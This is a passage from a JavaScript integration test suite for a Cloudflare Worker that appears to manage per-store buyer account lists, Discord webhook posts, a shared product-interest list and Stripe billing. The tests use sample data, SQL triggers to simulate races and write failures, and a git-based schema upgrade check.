    assert.equal(await bad({ ...tbase, store: "walmart", files: tfiles }), 400);
    assert.equal(await bad({ ...tbase, store: "pokemoncenter", files: tfiles }), 400, "Pokémon Center has no account or IMAP list");
    const snapT = await mkSeal({ kind: "master-snap", v: 1, store: "target", rows: [] });
    const costcoSnap = (await mkFeed()).snap;
    const before = webhookPosts.length;
    const r = await (await slots("/master/post", bobKey, { ...tbase, files: [...tfiles].reverse(), snap: snapT, chg: { out: 1, add: 1, first: false } })).json();
    assert.equal(r.posted, true, JSON.stringify(r));
    const m = webhookPosts.slice(before).at(-1);
    assert.ok(m.content.startsWith("📋 **Target master list** · **1 approved slot** from **1 buyer**"), m.content);
    assert.match(m.content, /\*\*@mia\*\* approved 2/); assert.match(m.content, /\*\*@mia\*\* pulled 2/, "Mia One's pull above and Mia T1's");
    assert.match(m.content, /master-target-changes\.txt/);
    assert.ok(!m.content.includes("Costco"), m.content);
    assert.deepEqual(m.files.map((f) => f.name), tfiles.map((f) => f.name), "in a fixed order");
    const st3 = await mkStatus();
    assert.deepEqual([st3.stores.target.postedUpTo, st3.stores.target.postedSlots], [tbase.upTo, 1]);
    assert.deepEqual([st3.postedUpTo, st3.postedAt], [st2.postedUpTo, st2.postedAt], "Costco's last post as it was");
    assert.equal((await feedOf("target")).snap, snapT);
    assert.equal((await mkFeed()).snap, costcoSnap, "Costco's record as it was");
    assert.deepEqual(await (await slots("/master/post", bobKey, { ...tbase, files: tfiles })).json(), { ok: true, already: true });
    // Pokémon Center's post goes on its own.
    const pfiles = [{ name: "master-pokemoncenter-profile-stellar.json", text: "[]" }, { name: "master-pokemoncenter-profile-valor.json", text: "{}" }];
    assert.equal((await (await slots("/master/post", bobKey, { store: "pokemoncenter", upTo: st3.stores.pokemoncenter.changedAt, slots: 1, buyers: 1, files: pfiles })).json()).posted, true);
    assert.ok(webhookPosts.at(-1).content.startsWith("📋 **Pokémon Center master list** · **1 approved slot** from **1 buyer**"), webhookPosts.at(-1).content);
    // A Reassign of an assigned Target account: Target's list changes, and its feed has the new account.
    await new Promise((ok) => setTimeout(ok, 5));
    // The list's link again (a test above let it expire).
    approvalSql(`UPDATE account_lists SET created_at = ${Date.now()} WHERE id = '${new URL(lsLink).pathname.split("/").pop()}'`);
    await reassignTo(given, { how: "list", old: "free" });
    const now = masterFor("Mia T2")[0];
    assert.notEqual(now.email_norm, given.email_norm);
    const st4 = await mkStatus();
    assert.ok(st4.stores.target.changedAt > st3.stores.target.changedAt, "a reassign is a change of Target's list");
    assert.equal(dbRows(`SELECT COUNT(*) AS n FROM master_events WHERE kind = 'reassign:target' AND key_hash = '${miaHash}'`)[0].n, 1);
    assert.deepEqual((await feedOf("target")).assigned.filter((a) => a.p === "mia t2").map((a) => a.e).at(-1), now.email);
    // A buyer's FAFO's slots from before at each store (page 1.9.173): their counts kept; an older page's Costco-only one
    // for the same vault doesn't replace it.
    const g = await (await getAuth("/master/backfill?v=vaultstores1", miaKey)).json();
    assert.equal(g.stores, true);
    const sealedBf = await mkSeal({ v: 1, kind: "backfill", groups: [{ store: "Target", storeKey: "target", csv: slotCsv([slotRow("Mia T9", "mia.t9@example.com")]), aycd: null, logins: "", asg: [0, 0], imap: "" }] });
    const bfBody = { pub: mkPub, sig: "st1", slots: 1, v: "vaultstores1", sealed: sealedBf };
    assert.equal((await slots("/master/backfill", miaKey, { ...bfBody, stores: { costco: 1, target: 1, pokemoncenter: 0 } })).status, 400, "the counts must add up");
    assert.equal((await slots("/master/backfill", miaKey, { ...bfBody, stores: { costco: 0, target: 1.5, pokemoncenter: 0 } })).status, 400);
    await new Promise((ok) => setTimeout(ok, 5));
    assert.equal((await slots("/master/backfill", miaKey, { ...bfBody, stores: { costco: 0, target: 1, pokemoncenter: 0 } })).status, 200);
    const bfId = `bf:${miaHash}:vaultstores1`;
    assert.deepEqual(dbRows(`SELECT store, slots FROM master_item_stores WHERE id = '${bfId}' ORDER BY store`).map((x) => [x.store, x.slots]), [["costco", 0], ["pokemoncenter", 0], ["target", 1]]);
    const st5 = await mkStatus();
    assert.ok(st5.stores.target.changedAt > st4.stores.target.changedAt, "Target's list changed");
    assert.equal(st5.stores.pokemoncenter.changedAt, st4.stores.pokemoncenter.changedAt, "Pokémon Center's didn't");
    assert.ok((await feedOf("target")).items.some((x) => x.id === bfId) && !(await mkFeed()).items.some((x) => x.id === bfId));
    // Each store's own signature (page 1.9.173): only the store whose slots changed is a change of its list.
    const evN = (k) => dbRows(`SELECT COUNT(*) AS n FROM master_events WHERE kind = '${k}' AND key_hash = '${miaHash}'`)[0].n;
    const sg = (sigs, sig) => slots("/master/backfill", miaKey, { ...bfBody, sig, stores: { costco: 0, target: 1, pokemoncenter: 0 }, sigs });
    assert.equal((await sg({ costco: "c1", target: "Bad Sig!" }, "st2")).status, 400);
    assert.equal((await sg({ costco: "c1", target: "t1", pokemoncenter: "p1" }, "st2")).status, 200);
    const [t0, p0, c0] = [evN("backfill:target"), evN("backfill:pokemoncenter"), evN("backfill")];
    assert.equal((await sg({ costco: "c1", target: "t2", pokemoncenter: "p1" }, "st3")).status, 200);
    assert.deepEqual([evN("backfill:target"), evN("backfill:pokemoncenter"), evN("backfill")], [t0 + 1, p0, c0], "Target's alone");
    assert.equal((await sg({ costco: "c1", target: "t2", pokemoncenter: "p1" }, "st4")).status, 200);
    assert.deepEqual([evN("backfill:target"), evN("backfill:pokemoncenter"), evN("backfill")], [t0 + 1, p0, c0], "none changed: no list's change");
    assert.equal(dbRows(`SELECT sig FROM master_item_stores WHERE id = '${bfId}' AND store = 'target'`)[0].sig, "t2");
    const old = await (await slots("/master/backfill", miaKey, { ...bfBody, sig: "old1", slots: 0, sealed: await mkSeal({ v: 1, kind: "backfill", groups: [] }) })).json();
    assert.equal(old.same, true, "an older page's Costco-only list doesn't replace a newer page's");
    assert.equal(dbRows(`SELECT slots FROM master_item_stores WHERE id = '${bfId}' AND store = 'target'`)[0].slots, 1);
    // A backfill with store rows ends the wait for those stores.
    approvalSql(`UPDATE master_state SET v = '${Date.now() + 1000}' WHERE k = 'since_stores'`);
    const w3 = await mkStatus();
    assert.ok(!w3.waitingBy.target.includes("@mia") && !w3.waitingBy.pokemoncenter.includes("@mia"), JSON.stringify(w3.waitingBy));
    approvalSql(`UPDATE master_state SET v = '${sinceStores}' WHERE k = 'since_stores'`);
    // 40 requests a day, however many stores each changes (one writes an event per store, at one time).
    const done = dbRows(`SELECT COUNT(DISTINCT at) AS n FROM master_events WHERE key_hash = '${miaHash}' AND (kind IN ('backfill', 'heard') OR kind LIKE 'backfill:%') AND at > ${Date.now() - 86400000}`)[0].n;
    assert.ok(done < 40, "room left: " + done);
    for (let i = done; i < 40; i++) {
      await new Promise((ok) => setTimeout(ok, 3));
      const r = await slots("/master/backfill", miaKey, { ...bfBody, sig: "lim" + i, slots: 3, stores: { costco: 1, target: 1, pokemoncenter: 1 }, sigs: { costco: "c" + i, target: "t" + i, pokemoncenter: "p" + i } });
      assert.equal(r.status, 200, "request " + (i + 1));
    }
    await new Promise((ok) => setTimeout(ok, 3));
    assert.equal((await slots("/master/backfill", miaKey, { ...bfBody, sig: "lim99", slots: 3, stores: { costco: 1, target: 1, pokemoncenter: 1 }, sigs: { costco: "c99", target: "t99", pokemoncenter: "p99" } })).status, 429);
    assert.ok(evN("backfill:target") - t0 >= 40 - done, "three stores' events for each");
  });
  await test("master list: off keeps nothing (the sealed rows go) and stops keeping batches; on again starts over", async () => {
    assert.equal((await slots("/master/on", bobKey, { on: "no" })).status, 400);
    assert.deepEqual(await (await slots("/master/on", bobKey, { on: false })).json(), { ok: true, on: false });
    assert.deepEqual(mkRows(), [], "nothing kept");
    assert.deepEqual(dbRows("SELECT k FROM master_state WHERE k LIKE 'posted_snap%'"), [], "nor the last list's record");
    assert.deepEqual(dbRows("SELECT id FROM master_item_stores"), [], "nor each store's counts");
    const st = await mkStatus();
    assert.deepEqual([st.on, st.off, st.waiting], [false, true, []]);
    assert.deepEqual(await mkFeed(), { on: false, items: [], pulls: [], changedAt: 0 });
    assert.deepEqual(await (await getAuth("/master/backfill?v=vaultone1", miaKey)).json(), { on: false });
    assert.equal((await slots("/master/backfill", miaKey, { pub: mkPub, sig: "a", slots: 0, v: "vaultone1", sealed: await mkSeal({}) })).status, 409);
    assert.equal((await slots("/master/post", bobKey, { upTo: Date.now(), slots: 0, buyers: 0, files: mkFiles() })).status, 409);
    const s = await coSend(miaKey);
    assert.ok(!mkRows().some((x) => x.id === s.d.id), "not kept while off");
    const sinceOff = (await mkStatus()).since;
    await new Promise((ok) => setTimeout(ok, 5));
    assert.deepEqual(await (await slots("/master/on", bobKey, { on: true })).json(), { ok: true, on: true });
    const on = await mkStatus();
    assert.equal(on.on, true);
    assert.ok(on.since > sinceOff, "on again: it starts again, as everything kept was deleted");
    assert.ok(on.waiting.includes("@mia"), "and mia's approved slots from before are waited on again");
    const t = await coSend(miaKey);
    assert.ok(mkRows().some((x) => x.id === t.d.id), "kept again");
    await approvePost(approveLink(t.posts[0].content), "decline");
  });
  await test("master list: a batch sealed for an older key isn't served once the owner confirms a new one", async () => {
    const s = await coSend(miaKey);
    await approvePost(approveLink(s.posts[0].content), "approve");
    assert.ok((await mkFeed()).items.some((x) => x.id === s.d.id));
    const since1 = (await mkStatus()).since;
    const snapOld = await mkSeal({ kind: "master-snap", v: 1, rows: [] });
    const st0 = await mkStatus();
    assert.equal((await (await slots("/master/post", bobKey, { upTo: st0.changedAt, slots: 0, buyers: 0, force: true, files: mkFiles(), snap: snapOld, pub: mkPub, chg: { out: 0, add: 0 } })).json()).posted, true);
    assert.equal((await mkFeed()).snap, snapOld);
    await new Promise((ok) => setTimeout(ok, 5));
    const nk = await newCollectKey();
    const before = webhookPosts.length;
    await slots("/submit/key", bobKey, { pub: nk.pub, name: "Owner" });
    await keyPost(keyLink((await waitPost(before, "the new master-list key's post")).content), "confirm");
    const f = await mkFeed();
    assert.equal(f.pub, nk.pub);
    assert.ok(!f.items.some((x) => x.id === s.d.id), "made for the old key");
    assert.equal(f.snap, null, "nor a list's record sealed for it");
    const st = await mkStatus();
    assert.ok(st.since > since1, "it starts again for the new key");
    assert.ok(st.waiting.includes("@mia"), "so buyers are waited on until their FAFO sends theirs for it: " + JSON.stringify(st.waiting));
    assert.deepEqual((await (await getAuth("/master/backfill?v=vaultone1", miaKey)).json()).have, [], "so buyers' FAFOs send theirs again for the new one");
    // Back to the key above, for the tests after.
    const b2 = webhookPosts.length;
    await slots("/submit/key", bobKey, { pub: mkPub, name: "Owner" });
    await keyPost(keyLink((await waitPost(b2, "the master-list key's post again")).content), "confirm");
    assert.equal((await getJson("/submit/key")).pub, mkPub);
  });

  console.log("\nInterests: products added once (INTEREST_ADDS; the owner's request, 2026-11-12)");
  // An addition goes onto a list the owner saved before it existed, once. Each case starts a worker on the same database with
  // nothing in memory, as a deploy does, so what's applied is read from D1 (interest_adds), not only the isolate's memory.
  // The owner's lists here use sample SKUs, so they never meet the added ones but where a case puts one in.
  const iRev = () => dbRows("SELECT rev FROM interest_list")[0].rev;
  const iFresh = async (port) => {
    stopWorker(workers.pop());
    await new Promise((r) => setTimeout(r, 1500));
    await startWorker("approval-off", port, ["REQUIRE_APPROVAL=", "REQUIRED_GUILD_ID=", "MIN_ACCOUNT_AGE_DAYS=0"], "approval");
  };
  const iMine = (it, n) => iItem(iNorm(it.sku), `Owner's name ${n}`, { store: it.store, set: "Owner's set" });   // the owner's version of an added product
  let iBefore;
  await test("interests: an addition whose products a saved list has already is only noted as applied; the owner's versions stay", async () => {
    assert.ok(ADDED.length >= 2, "an addition to test with");
    const list = [iItem("SAMPLE-1", "Sample Elite Trainer Box", { set: "Sample Set" }), ...ADDED.map((it, i) => iMine(it, i + 1))];
    const r = await iPut(bobKey, { rev: irev, items: list });
    assert.equal(r.status, 200, JSON.stringify(r.body)); irev = r.body.rev;
    sqlRun("DELETE FROM interest_adds");   // as if saved before the addition existed
    await iFresh(APPROVAL_PORT + 6);
    const g = await iGet(ginaKey);
    assert.equal(g.status, 200);
    assert.deepEqual(g.body, { rev: irev, owner: false, items: list.map(iShown), sent: null }, "the same list and rev: nothing to add");
    assert.deepEqual(iAdded(), ADD_IDS, "noted as applied");
    assert.equal(iRev(), irev, "nothing written");
  });
  await test("interests: a list saved before an addition gets the products it doesn't have at the end, once, with one new rev, even asked three times at once", async () => {
    // The owner keeps one added product (their version) and takes the rest off; then it's as if the addition were new.
    const list = [iItem("SAMPLE-1", "Sample Elite Trainer Box", { set: "Sample Set" }), iMine(ADDED[0], 1), iItem("SAMPLE-2", "Sample Booster Box", { set: "Sample Set" })];
    const r = await iPut(bobKey, { rev: irev, items: list });
    assert.equal(r.status, 200, JSON.stringify(r.body)); irev = r.body.rev;
    assert.deepEqual((await iGet(ginaKey)).body.items, list.map(iShown), "applied already: the ones taken off stay off");
    sqlRun("DELETE FROM interest_adds");
    await iFresh(APPROVAL_PORT + 7);
    const missing = ADDED.filter((it) => !list.some((x) => iKey(x) === iKey(it)));
    assert.equal(missing.length, ADDED.length - 1);
    const want = [...list.map(iShown), ...missing.map(iSeedShown)];
    const answers = await Promise.all([iGet(ginaKey), iGet(bobKey), iGet(ginaKey)]);
    for (const a of answers) {
      assert.equal(a.status, 200);
      assert.equal(a.body.rev, irev + 1, "one new rev, so every FAFO fetches it");
      assert.deepEqual(a.body.owner ? a.body.items.map(iShown) : a.body.items, want, "the list as it was, then the missing ones in the addition's order, each once; the owner's version kept");
    }
    assert.equal(iRev(), irev + 1, "written once");
    assert.deepEqual(iAdded(), ADD_IDS, "noted as applied");
    irev += 1; iBefore = list;
    // An added product's TCGplayer picture is served, as the list shows it (650002 and 600001 are the stand-in's failures).
    const pic = missing.find((it) => it.tcg && !["650002", "600001"].includes(iNorm(it.tcg)));
    if (pic) assert.equal((await iPicGet("t" + iNorm(pic.tcg))).status, 200, "its picture");
  });
  await test("interests: asked again, nothing changes; a change made from the list before the addition is refused once", async () => {
    const g = await iGet(ginaKey);
    assert.equal(g.body.rev, irev);
    assert.deepEqual((await iGet(ginaKey, "?rev=" + irev)).body, { rev: irev, owner: false, same: true, sent: null });
    const stale = await iPut(bobKey, { rev: irev - 1, items: iBefore });
    assert.equal(stale.status, 409); assert.deepEqual(stale.body, { error: "changed", rev: irev }, "the owner's FAFO reloads the list, with the added products");
    assert.equal(iRev(), irev, "nothing written");
  });
  await test("interests: an added product the owner takes off stays off, also in a worker that starts from nothing", async () => {
    const cur = (await iGet(bobKey)).body;
    const gone = cur.items.at(-1);
    assert.ok(ADDED.some((it) => iKey(it) === iKey(gone)), "an added one");
    const r = await iPut(bobKey, { rev: irev, items: cur.items.slice(0, -1) });
    assert.equal(r.status, 200, JSON.stringify(r.body)); irev = r.body.rev;
    const after = (await iGet(ginaKey)).body;
    assert.equal(after.rev, irev);
    assert.deepEqual(after.items.map(iKey), cur.items.slice(0, -1).map(iKey), "not added again");
    await iFresh(APPROVAL_PORT + 8);
    assert.deepEqual((await iGet(ginaKey)).body, after, "the same list and rev in a worker that reads what was applied from the database");
    assert.equal(iRev(), irev, "nothing written");
    iBefore = after;
  });
  await test("interests: an addition that can't be written just now leaves the list as it was read, and goes on at the next read", async () => {
    // As if the addition were new (the one product taken off above is missing), with its marker's write failing, which rolls
    // back the list's write in the same batch: the list is still read, by buyers, batches and pictures alike.
    sqlRun("DELETE FROM interest_adds");
    sqlRun("CREATE TRIGGER iadd_test_fail BEFORE INSERT ON interest_adds BEGIN SELECT RAISE(ABORT, 'test'); END");
    try {
      await iFresh(APPROVAL_PORT + 9);
      const g = await iGet(ginaKey);
      assert.equal(g.status, 200, JSON.stringify(g.body));
      assert.deepEqual(g.body, iBefore, "the list and rev as saved");
      assert.equal(iRev(), irev, "nothing written");
      assert.deepEqual(iAdded(), []);
    } finally { await dropTriggerVerified("iadd_test_fail"); }
    const g = await iGet(ginaKey);
    assert.equal(g.body.rev, irev + 1, "written at the next read");
    assert.equal(g.body.items.length, iBefore.items.length + 1, "the one missing product added");
    assert.deepEqual(g.body.items.slice(0, -1), iBefore.items, "at the end");
    assert.deepEqual(iAdded(), ADD_IDS, "noted as applied");
    irev += 1;
  });
  // While this worker deploys, the worker from before answers too. Its seed had the rev before this one's, so its first save
  // has this seed's rev (the review of 1.9.143).
  const iSql = (v) => "'" + JSON.stringify(v).replace(/'/g, "''") + "'";
  await test("interests: a first list the worker from before saves after this one read the seed is never saved over (409), and gets the additions with a new rev", async () => {
    sqlRun("DELETE FROM interest_list"); sqlRun("DELETE FROM interest_adds");
    await iFresh(APPROVAL_PORT + 11);
    assert.equal((await iGet(bobKey)).body.rev, SEED_REV, "the seed again");
    // The other worker's save comes between this one's read of the seed and its write: a trigger puts it in just before.
    const theirs = [iItem("SAMPLE-OLD", "Sample Old Worker Box", { set: "Sample Set" })];
    sqlRun(`CREATE TRIGGER ilist_test_old BEFORE INSERT ON interest_list WHEN NOT EXISTS (SELECT 1 FROM interest_list WHERE id = 1)
      BEGIN INSERT INTO interest_list (id, rev, items, updated_at) VALUES (1, ${SEED_REV}, ${iSql(theirs)}, 0); END`);
    let r;
    try { r = await iPut(bobKey, { rev: SEED_REV, items: [iItem("SAMPLE-NEW", "Sample New Worker Box")] }); }
    finally { await dropTriggerVerified("ilist_test_old"); }
    assert.equal(r.status, 409, JSON.stringify(r.body));
    assert.deepEqual(r.body, { error: "changed", rev: SEED_REV + 1 }, "the owner's FAFO reloads the list that was saved, with the additions");
    assert.deepEqual((await iGet(ginaKey)).body, { rev: SEED_REV + 1, owner: false, items: [...theirs.map(iShown), ...ADDED.map(iSeedShown)], sent: null });
    assert.equal(iRev(), SEED_REV + 1);
    assert.deepEqual(iAdded(), ADD_IDS);
  });
  await test("interests: a list the worker from before saved at the seed's rev, with every added product already, gets a new rev, so a FAFO with the seed's fetches it", async () => {
    const list = [iItem("SAMPLE-OLD", "Sample Old Worker Box", { set: "Sample Set" }), ...ADDED.map((it, i) => iMine(it, i + 1))];
    sqlRun(`UPDATE interest_list SET rev = ${SEED_REV}, items = ${iSql(list)}`); sqlRun("DELETE FROM interest_adds");
    await iFresh(APPROVAL_PORT + 12);
    assert.deepEqual((await iGet(ginaKey, "?rev=" + SEED_REV)).body, { rev: SEED_REV + 1, owner: false, items: list.map(iShown), sent: null }, "not the seed's rev: the list as saved");
    assert.equal(iRev(), SEED_REV + 1, "only the rev written");
    assert.deepEqual(iAdded(), ADD_IDS, "noted as applied with it");
    assert.deepEqual((await iGet(bobKey, "?rev=" + (SEED_REV + 1))).body, { rev: SEED_REV + 1, owner: true, same: true });
  });
  await test("interests: a call that read the list just before another applied an addition answers the list saved since, not the one it read", async () => {
    // Requests to the local runtime can't time this race, so the worker's interests code runs here in Node: isolates on one
    // SQLite database made from schema.sql, with the other call let in right after this one's read of the list, from
    // another isolate or the same one.
    const { DatabaseSync } = await import("node:sqlite");
    const { pathToFileURL } = await import("node:url");
    const src = readFileSync(join(root, "src", "index.js"), "utf8");
    const code = src.slice(src.indexOf("// ---- interests"), src.indexOf("// The picture an item shows"));
    let n = 0;
    const isolate = async () => {
      const file = join(tmp, `interests-${++n}.mjs`);
      writeFileSync(file, `import { INTEREST_SEED, INTEREST_ADDS } from ${JSON.stringify(pathToFileURL(join(root, "src", "interest-seed.js")).href)};\n${code}\nexport { interestList };\n`);
      return import(pathToFileURL(file).href);
    };
    const db = new DatabaseSync(":memory:");
    db.exec(readFileSync(join(root, "schema.sql"), "utf8"));
    let then = null;   // run once, right after the next read of the list
    const stmt = (sql, args = []) => ({ sql, args, bind: (...a) => stmt(sql, a),
      first: async () => { const r = db.prepare(sql).get(...args) ?? null; if (then && sql.startsWith("SELECT rev, items")) { const f = then; then = null; await f(); } return r; },
      all: async () => ({ results: db.prepare(sql).all(...args) }) });
    const env = { DB: { prepare: (sql) => stmt(sql), batch: async (list) => {
      db.exec("BEGIN");
      try { const out = list.map((s) => ({ meta: { changes: Number(db.prepare(s.sql).run(...s.args).changes) } })); db.exec("COMMIT"); return out; }
      catch (e) { db.exec("ROLLBACK"); throw e; }
    } } };
    for (const same of [false, true]) {
      db.exec("DELETE FROM interest_adds; DELETE FROM interest_list");
      db.prepare("INSERT INTO interest_list (id, rev, items, updated_at) VALUES (1, 7, ?, 0)").run(JSON.stringify([iItem("SAMPLE-1", "Sample Elite Trainer Box")]));
      const A = await isolate(), B = same ? A : await isolate();
      let a;
      then = async () => { a = await A.interestList(env); };
      const b = await B.interestList(env);
      const row = db.prepare("SELECT rev, items FROM interest_list").get(), now = { rev: 8, items: JSON.parse(row.items) };
      const where = same ? "in the same isolate" : "in another isolate";
      assert.equal(row.rev, 8, "the other call applied the addition, " + where);
      assert.deepEqual(a, now);
      assert.deepEqual(b, now, "the list as saved now, " + where);
    }
  });

  console.log("\nPayments: off until the Stripe keys are set (2026-10-18)");
  // Bob's FAFO sends order alerts (above), so it's the owner's here.
  const acctOf = (e) => createHash("sha256").update("acct:" + String(e).trim().toLowerCase()).digest("hex");
  // Due dates (2026-11-12): the end of the Sunday after the order, US Eastern. The worker's own helpers, cut from its source,
  // so the dates expected are worked out as it works them out, from the line's own createdAt (never this computer's clock,
  // which could pass Eastern midnight between the two). The DST weeks below are checked against the instants the US rule
  // gives, worked out for next year's (so they're always ahead), too.
  const DUE = (() => {
    const src = readFileSync(join(root, "src", "index.js"), "utf8"), a = src.indexOf("const dayStart = "), b = src.indexOf("\n", src.indexOf("const dueWords = "));
    return new Function(src.slice(a, b) + "\nreturn { etDay, addDays, etMidnight, sundayEndAfter, sundayEndOnOrAfter, dueNow, dueText, dueWords };")();
  })();
  const DAY = 86400000;
  // Next year's daylight saving time Sundays in the US: the second Sunday of March (clocks forward) and the first of November
  // (back). Days are YYYY-MM-DD.
  const DST_YEAR = new Date().getUTCFullYear() + 1;
  const nthSunday = (m, n) => { const f = new Date(Date.UTC(DST_YEAR, m - 1, 1)).getUTCDay(); return `${DST_YEAR}-${String(m).padStart(2, "0")}-${String(1 + (7 - f) % 7 + 7 * (n - 1)).padStart(2, "0")}`; };
  const DST_SPRING = nthSunday(3, 2), DST_FALL = nthSunday(11, 1);
  // A due date always ahead of what's owed from now (the Sunday after today): the Sunday after three weeks from today.
  const dueLater = () => DUE.sundayEndAfter(DUE.addDays(today, 21));
  // A line's due date as the worker writes it: the Sunday after its order's day, or after the day it was written if later.
  const dueFor = (orderAt, createdAt) => { const t = DUE.etDay(createdAt); return DUE.sundayEndAfter(orderAt > t ? orderAt : t); };
  // A due date in the past that's already a Sunday's end, so the move onto the Sunday rule (which only runs again for an hour
  // after it began, and the tests end that hour at once) could never move it.
  const pastDue = () => DUE.sundayEndOnOrAfter(Date.now() - 8 * DAY);
  // Something owed from now (Charge again, Keep, Undo waive, held lines released): due by the end of the Sunday after today,
  // as of some moment of the request between t0 and t1, or by `was`, its due date before, when that's later (the worker's
  // MAX(due_at, …): never earlier than it was).
  const dueNowIn = (t0, t1, got, was = 0) => [DUE.dueNow(t0), DUE.dueNow(t1)].map((d) => Math.max(d, was)).includes(got);
  const billOf = async (key) => { const r = await fetchOnce(BASE + "/billing", { headers: { authorization: "Bearer " + key }, cache: "no-store" }); assert.equal(r.status, 200); assert.equal(r.headers.get("cache-control"), "no-store"); return r.json(); };
  const ownFile = (rows, assigned = 0) => ({ store: "Target", storeKey: "target", kind: "profiles", text: slotCsv(rows.map(([n, e]) => slotRow(n, e || ""))), assigned });
  const loginsFile = (emails) => ({ store: "Target", storeKey: "target", kind: "logins", text: emails.map((e) => `${e}:Sample-Pw-1`).join("\r\n") });
  const submit = async (key, files, extra = {}) => fetchOnce(BASE + "/submissions", { method: "POST", headers: { authorization: "Bearer " + key, "content-type": "application/json" },
    body: JSON.stringify({ files, name: extra.name || "Sample buyer", slots: files.filter((f) => f.kind === "profiles").reduce((n, f) => n + f.text.split("\r\n").length - 1, 0), batch: extra.batch || "bl" + rid(), ...extra }) });
  // A buyer's license from Continue with Discord (approval off), once the channel has heard of it.
  // Requests go through fetchOnce: the database reads between them leave wrangler's idle connections closed.
  const api = (path, key, body) => fetchOnce(BASE + path, { method: body ? "POST" : "GET", headers: { ...(key ? { authorization: "Bearer " + key } : {}), "content-type": "application/json" }, body: body && JSON.stringify(body) });
  const adminGet = (path) => fetchOnce(BASE + path, { headers: { authorization: "Bearer test-admin-token" } });
  // Earlier tests used up the hour's sign-ins from this address (20): theirs are moved an hour back first.
  const newBuyer = async (who) => {
    sqlRun(`UPDATE requests SET created_at = created_at - 3600000 WHERE created_at > ${Date.now() - 3600000}`);
    const r = rid(), start = await fetchOnce(BASE + "/discord/start?r=" + r, { redirect: "manual" }), state = new URL(start.headers.get("location")).searchParams.get("state");
    await start.text();
    await (await passTerms(state, await fetchOnce(`${BASE}/discord/callback?state=${encodeURIComponent(state)}&code=${who}`, { redirect: "manual" }))).page.text();
    const st = await (await fetchOnce(BASE + "/discord/status/" + r)).json();
    assert.equal(st.status, "issued");
    await new Promise((ok) => setTimeout(ok, 400));
    return st.key;
  };
  let vicKey;
  const windowsOf = (batch) => dbRows(`SELECT store, store_name, profile, acct_hash, pulled_at FROM billing_accounts WHERE batch = '${batch}' ORDER BY id`);
  await test("payments off: GET /billing says so; reports, Stripe and the webhook do nothing", async () => {
    assert.deepEqual(await billOf(ginaKey), { on: false });
    assert.equal((await api("/billing", null)).status, 401);
    assert.equal((await api("/billing", "PVLT-NOPE-NOPE-NOPE-NOPE")).status, 401);
    const r = await api("/billing/checkouts", ginaKey, { orders: [{ account: "sample.buyer@example.com", store: "target", orderNo: "OFF-1", at: today, stage: "placed" }] });
    assert.deepEqual(await r.json(), { ok: true, added: 0, canceled: 0, ignored: 1 });
    assert.equal((await api("/billing/checkout", ginaKey, { kind: "pay" })).status, 409);
    assert.equal((await api("/billing/list", bobKey, { name: "Owner" })).status, 503);
    assert.equal((await fetch(BASE + "/stripe/webhook", { method: "POST", body: "{}" })).status, 503);
    assert.deepEqual(dbRows("SELECT COUNT(*) AS n FROM billing_lines UNION ALL SELECT COUNT(*) FROM billing_config").map((x) => x.n), [0, 0], "nothing billed, nor when it started");
    // Payments that were on before (the keys taken away since): that they're off is noted, so orders from meanwhile aren't billed later.
    sqlRun(`INSERT INTO billing_config (k, v, updated_at) VALUES ('on_since:live', '1', 1)`);
    try {
      assert.deepEqual(await billOf(ginaKey), { on: false });
      assert.ok(Math.abs(Number(dbRows("SELECT v FROM billing_config WHERE k = 'off_seen'")[0].v) - Date.now()) < 300000, "off noted");
    } finally { sqlRun("DELETE FROM billing_config"); }
  });
  await test("payments off: a batch's own accounts are kept as hashes once it reaches the channel, never before", async () => {
    vicKey = await newBuyer("vic");
    const files = [ownFile([["Vic Own", "Vic.Own@example.com"], ["Vic Given", ""]], 1), loginsFile(["Vic.Own@example.com"])];
    const failed = "vof" + rid();
    webhookFail.push(500);
    assert.equal((await submit(vicKey, files, { batch: failed, name: "Vic" })).status, 502);
    assert.deepEqual(windowsOf(failed), [], "nothing for a batch that didn't post");
    const ok = "vok" + rid();
    assert.equal((await submit(vicKey, files, { batch: ok, name: "Vic" })).status, 200);
    assert.deepEqual(windowsOf(ok), [{ store: "target", store_name: "Target", profile: "Vic Own", acct_hash: acctOf("vic.own@example.com"), pulled_at: null }], "the login's row; the assigned one had no email");
    assert.ok(!JSON.stringify(dbRows("SELECT * FROM billing_accounts")).includes("@"), "never an email");
  });

  console.log("\nPayments (Stripe)");
  const STRIPE = [`STRIPE_API_BASE=http://127.0.0.1:${DISCORD_PORT}/stripe`, "STRIPE_WEBHOOK_SECRET=fake_webhook_secret_not_real"];
  await test("schema.sql brings the last release's database to the same tables and indexes as a new one (db:init can't add columns)", async () => {
    // The last release's: on a branch, main's where it forked (the deploy Action only deploys main, so a table a branch's
    // own commit made and a later one changed was never in a database); otherwise the committed one if this one isn't
    // committed yet, else the one before the last commit that changed it (on main, the merge before; its parent needs
    // history: a checkout with fetch-depth 2 or more).
    const git = (...a) => execFileSync("git", a, { cwd: root, stdio: ["ignore", "pipe", "ignore"] }).toString();
    let old;
    try {
      const now = readFileSync(join(root, "schema.sql"), "utf8");
      try { old = git("show", `${git("merge-base", "HEAD", "origin/main").trim()}:license-worker/schema.sql`); } catch { old = ""; }
      if (!old || old === now) {
        old = git("show", "HEAD:license-worker/schema.sql");
        if (old === now) old = git("show", `${git("log", "--first-parent", "-n", "1", "--format=%H", "--", "schema.sql").trim()}^:license-worker/schema.sql`);
      }
    } catch { console.log("    (no git history here: skipped)"); return; }
    writeFileSync(join(tmp, "schema-old.sql"), old);
    const d1 = (dir, args) => execFileSync(process.execPath, [...wrangler, "d1", "execute", "orbit-license", "--local", "--persist-to", join(tmp, dir), ...args], { cwd: root, env, stdio: "pipe" });
    d1("upgraded", ["--file", join(tmp, "schema-old.sql")]); d1("upgraded", ["--file", "schema.sql"]); d1("upgraded", ["--file", "schema.sql"]);
    d1("fresh", ["--file", "schema.sql"]);
    const q = (dir, sql) => JSON.parse(d1(dir, ["--command", sql, "--json"]).toString())[0].results;
    const cols = (dir) => q(dir, `SELECT m.name AS t, p.cid, p.name, p.type, p."notnull" AS nn, p.dflt_value, p.pk FROM sqlite_master m JOIN pragma_table_info(m.name) p
      WHERE m.type = 'table' AND m.name NOT LIKE 'sqlite_%' AND m.name NOT LIKE '_cf_%' ORDER BY m.name, p.cid`);
    const idx = (dir) => q(dir, "SELECT name, tbl_name, sql FROM sqlite_master WHERE type = 'index' AND sql IS NOT NULL ORDER BY name");
    const fresh = cols("fresh");
    assert.ok(fresh.some((c) => c.t === "billing_lines" && c.name === "dispute_answer") && fresh.some((c) => c.t === "billing_accounts"), "the billing tables are there");
    assert.deepEqual(cols("upgraded"), fresh, "every table's columns");
